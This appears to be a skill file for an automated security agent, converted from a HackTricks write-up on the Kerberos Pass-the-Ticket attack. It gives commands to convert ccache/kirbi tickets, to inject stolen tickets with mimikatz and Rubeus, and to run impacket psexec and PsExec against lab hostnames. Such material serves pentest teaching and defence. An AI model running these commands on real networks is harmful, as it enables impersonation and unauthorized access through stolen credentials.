---
id: challenge-pass-the-ticket-b2ec57
name: Pass the Ticket
description: In the Pass The Ticket (PTT) attack method, attackers steal a user's authentication ticket instead of their password or hash values. This stolen ticket is then used to impersonate the user, gaining unauthorized access to resources and services within a network. Read: Harvesting tickets from Windows Harvesting tickets from Linux
category: misc
triggers: [pass the ticket, general, unknown, pass, ticket]
tools: [python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-c3390b9e84a1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Pass the Ticket

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c3390b9e84a1.json` (`TECH-1A1AFAD2ADB3BC5B`)
**Source validation:** `imported`

## When to use

- Pass the Ticket
- general
- Unknown

## Steps

### 1. **Swaping Linux and Windows tickets between platforms**

The ticket\_converter tool converts ticket formats using just the ticket itself and an output file. In Windows Kekeo can be used.

```bash
python ticket_converter.py velociraptor.ccache velociraptor.kirbi
Converting ccache => kirbi

python ticket_converter.py velociraptor.kirbi velociraptor.ccache
Converting kirbi => ccache
```

**Expected:** output file.

### 2. Pass The Ticket Attack

{% code title="Linux" %} {% code title="Windows" %}

```bash
export KRB5CCNAME=/root/impacket-examples/krb5cc_1120601113_ZFxZpK
python psexec.py jurassic.park/trex@labwws02.jurassic.park -k -no-pass
```

### 3. Pass The Ticket Attack (command 2)

{% code title="Linux" %} {% code title="Windows" %}

```bash
#Load the ticket in memory using mimikatz or Rubeus
mimikatz.exe "kerberos::ptt [0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi"
.\Rubeus.exe ptt /ticket:[0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi
klist #List tickets in cache to cehck that mimikatz has loaded the ticket
.\PsExec.exe -accepteula \\lab-wdc01.jurassic.park cmd
```

## Placeholders to review

`KRB5CCNAME`, `JURASSIC`, `PARK`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
